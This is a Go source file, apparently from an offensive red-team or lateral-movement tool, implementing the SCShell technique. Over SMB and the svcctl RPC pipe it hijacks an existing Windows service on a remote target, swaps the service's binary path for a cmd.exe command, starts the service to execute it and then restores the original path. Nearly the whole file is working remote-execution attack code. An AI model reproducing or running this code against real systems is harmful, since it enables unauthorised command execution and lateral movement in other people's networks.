package exec

import (
	"fmt"
	"time"
)

// runSCShell hijacks the binary path of an existing service to execute a command,
// then restores the original path. No new service is created; no binary is written
// to disk. The technique requires the caller to have write access to the service.
//
// Reference: https://github.com/Mr-Un1k0d3r/SCShell
func runSCShell(command string, cfg *ExecConfig) (*ExecResult, error) {
	if cfg.ServiceName == "" {
		return nil, fmt.Errorf("SCShell requires --service: name of existing service to hijack")
	}

	s, err := dialSMB(cfg)
	if err != nil {
		return nil, err
	}
	defer s.close()

	if err := s.negotiate(); err != nil {
		return nil, fmt.Errorf("negotiate: %w", err)
	}
	if err := s.sessionSetup(); err != nil {
		return nil, fmt.Errorf("session setup: %w", err)
	}
	if err := s.treeConnect("IPC$"); err != nil {
		return nil, fmt.Errorf("tree connect IPC$: %w", err)
	}
	if err := s.createPipe("svcctl"); err != nil {
		return nil, fmt.Errorf("open svcctl pipe: %w", err)
	}
	if err := rpcBind(s, scmUUID); err != nil {
		return nil, fmt.Errorf("RPC bind SCM: %w", err)
	}

	scmHandle, err := openSCM(s)
	if err != nil {
		return nil, err
	}
	defer closeSvcHandle(s, scmHandle)

	svcHandle, err := openSvc(s, scmHandle, cfg.ServiceName)
	if err != nil {
		return nil, fmt.Errorf("open service %q: %w", cfg.ServiceName, err)
	}
	defer closeSvcHandle(s, svcHandle)

	// Save original binary path so we can restore it
	origPath, err := queryServiceConfig(s, svcHandle)
	if err != nil || origPath == "" {
		// Use a safe default if we cannot read the original
		origPath = `C:\Windows\system32\svchost.exe`
		fmt.Printf("[!] Could not query original service path, will restore to %s\n", origPath)
	} else {
		fmt.Printf("[*] SCShell: saved original path %q\n", origPath)
	}

	// Replace binary path with our command wrapped in cmd.exe
	binPath := `%COMSPEC% /Q /c ` + command
	fmt.Printf("[*] SCShell: hijacking service %q on %s\n", cfg.ServiceName, cfg.Target)

	if err := changeServiceConfig(s, svcHandle, binPath); err != nil {
		return nil, fmt.Errorf("ChangeServiceConfig: %w", err)
	}

	// Start the service (executes our command)
	if err := startSvc(s, svcHandle); err != nil {
		fmt.Printf("[!] StartService: %v (command may still execute)\n", err)
	}

	// Wait for execution then restore
	time.Sleep(2 * time.Second)

	if err := changeServiceConfig(s, svcHandle, origPath); err != nil {
		fmt.Printf("[!] Failed to restore service path: %v\n", err)
	} else {
		fmt.Printf("[+] SCShell: restored service %q path\n", cfg.ServiceName)
	}

	var output string
	if cfg.ReadOutput && cfg.OutputFile != "" {
		output, _ = readOutputFile(cfg, cfg.OutputFile)
	}

	return &ExecResult{Method: MethodSCShell, Target: cfg.Target, Command: command, Output: output}, nil
}
